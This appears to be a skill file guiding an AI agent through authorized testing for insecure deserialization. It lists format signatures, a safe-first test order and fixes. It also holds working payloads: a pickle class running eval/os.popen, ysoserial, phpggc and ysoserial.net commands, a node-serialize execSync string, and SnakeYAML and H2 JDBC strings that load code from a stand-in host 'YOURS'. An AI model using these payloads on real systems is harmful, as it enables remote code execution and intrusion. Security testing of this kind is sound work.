---
name: insecure-deserialization
description: "Insecure deserialization exploitation. Use when a target deserializes untrusted data (Java, PHP, .NET, Python)."
metadata:
  user-invocable: "true"
---

# Insecure Deserialization

## Start here

Use when the app takes back a whole object that it made before: in a cookie, a hidden field, a token, a cache or queue
message, an import file.

Recognise it (decode base64 and URL encoding first; H4sI is gzip: unpack it and look again)
   rO0AB, or bytes ac ed 00 05      Java            also Content-Type: application/x-java-serialized-object
   O:4:"User":2:{   a:2:{s:4:       PHP
   gASV   gAWV   gAN9 or gAJ9       Python pickle (protocol 4, 5, 3, 2)
   AAEAAAD/////                     .NET BinaryFormatter            __VIEWSTATE: ASP.NET, see below
   BAh                              Ruby Marshal (old Rails cookies)
   "$type":  "@type":  "@class":    JSON that names a class: Json.NET, fastjson, Jackson
   !!python/  !!java.  !ruby/       YAML that names a class
   _$$ND_FUNC$$_                    node-serialize
A JWT or a Flask cookie (two dots, signed JSON) is none of these: jwt, session-management.

Test, the harmless thing first
1. Signed? Change one byte in the middle. "Invalid signature" or a fresh login: you need the key first (api-key-leaks,
   python-web, php-frameworks, dotnet-web). Another error, with a class or a parser in it: it is read unchecked.
2. PHP: change a value and keep the lengths right: s:4:"user" to s:5:"admin", b:0 to b:1. Is the change believed?
3. Does it build what you send? Something that only waits or only calls:
   Java     java -jar ysoserial.jar URLDNS http://ONE-TIME-NAME/ | base64 -w0      a DNS lookup; needs no library on the server
   Python   a pickle that sleeps (below), 0 against 5 seconds
   fastjson {"@type":"java.net.Inet4Address","val":"ONE-TIME-NAME"}
   osm has no public DNS: for the two lookups a person needs a callback service outside.
4. Only then a command, and only id: the chain must fit the libraries of the server. Java: ysoserial, CommonsCollections and
   CommonsBeanutils first. PHP: phpggc -l FRAMEWORK. .NET: ysoserial.net.

Proof
- The lookup or call with your one-time name, a 0/5 s difference that repeats, or the output of id.
- Or the changed field that the server believed: your own test account with a role it doesn't have.
- No file writes, no shells. In a queue or a cache your object also reaches other machines: ask the program first.

Do not report
- The format alone: a Java or PHP object in a cookie that is signed and checked.
- An error 500 for broken data. But ClassNotFoundException or "incomplete object" with a class that you named is a strong
  lead: it was read.
- No reaction proves nothing: library or version may differ. Say "not shown", not "safe".

## Reference

### Python

```python
import base64, pickle, time
class W:
    def __init__(s, n): s.n = n
    def __reduce__(s): return (time.sleep, (s.n,))
for n in (0, 5): print(n, base64.b64encode(pickle.dumps(W(n))).decode())
```

For output: `return (eval, ("__import__('os').popen('id').read()",))`, if the app shows the object.
YAML with an unsafe loader: `!!python/object/apply:time.sleep [5]`. Model files (.pkl, .pt, joblib) are pickles too.

### PHP

- `unserialize()` on your text. Magic methods run by themselves: `__wakeup`, `__destruct`, `__toString`.
- phar: before PHP 8.0 file functions (`file_exists`, `getimagesize`, `is_file`) on `phar://upload.jpg` read an object out of the
  archive; from 8.0 only an explicit `getMetadata()` does.
- [phpggc](https://github.com/ambionics/phpggc): `phpggc -i Monolog/RCE1`, `phpggc -b Monolog/RCE1 system id`; -p phar makes the archive.
- A value with the wrong type (`i:0`, `b:1` in place of a text) against == : type-juggling.

### Java

- Sinks: `ObjectInputStream.readObject`, `XMLDecoder`, `XStream.fromXML`, Jackson with default typing or `@JsonTypeInfo(use=CLASS)`,
  fastjson `parse`, SnakeYAML `load`, RMI and JMX (java-rmi), JMS.
- SnakeYAML before 2.0, calls you: `!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["http://YOURS/"]]]]`
- [ysoserial](https://github.com/frohoff/ysoserial); [marshalsec](https://github.com/mbechler/marshalsec) for JSON, YAML, Hessian and JNDI.
- Recent Java versions may need `--add-opens` to run ysoserial: take Java 8.

### .NET

- Sinks: `BinaryFormatter`, `SoapFormatter`, `LosFormatter`, `NetDataContractSerializer`, `ObjectStateFormatter`, `XmlSerializer` with a type of
  yours, Json.NET with `TypeNameHandling` other than None.
- `__VIEWSTATE`: a hole only if the MAC is off (old versions) or the machineKey is known (from web.config or a published list): dotnet-web.
- [ysoserial.net](https://github.com/pwntester/ysoserial.net): `ysoserial.exe -g ObjectDataProvider -f Json.Net -c "ping YOURS"`

### Ruby and Node

- `Marshal.load`; `YAML.load` is safe from Psych 4 (Ruby 3.1) on, `YAML.unsafe_load` is not. Chains depend on the version of Ruby.
- node-serialize, `unserialize()`; the () at the end makes it run at once:

```json
{"rce":"_$$ND_FUNC$$_function(){require('child_process').execSync('sleep 5')}()"}
```

### Also look at

- Data that goes through a store: what you save is read later by a worker in another language or service (second-order, backend-service).
- A list of forbidden classes: another chain, or another format that the same endpoint accepts.

### Fix to name in the report

- Plain JSON into a fixed class. If it must stay: check a signature before reading, and a list of allowed classes
  (Java ObjectInputFilter, PHP `allowed_classes`, Python a restricted `find_class`).

### References

- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Insecure%20Deserialization
- https://portswigger.net/web-security/deserialization

## Also: connection strings, models
- "Test connection" and JDBC addresses are code too: H2 INIT=RUNSCRIPT FROM 'http://YOURS/x.sql', MySQL allowLoadLocalInfile and autoDeserialize, PostgreSQL socketFactory (CVE-2022-21724). First an address of yours:
  does it call, and with which password? An allow-list of hosts and options is the fix, escaping is none.
- Model files: model-files.
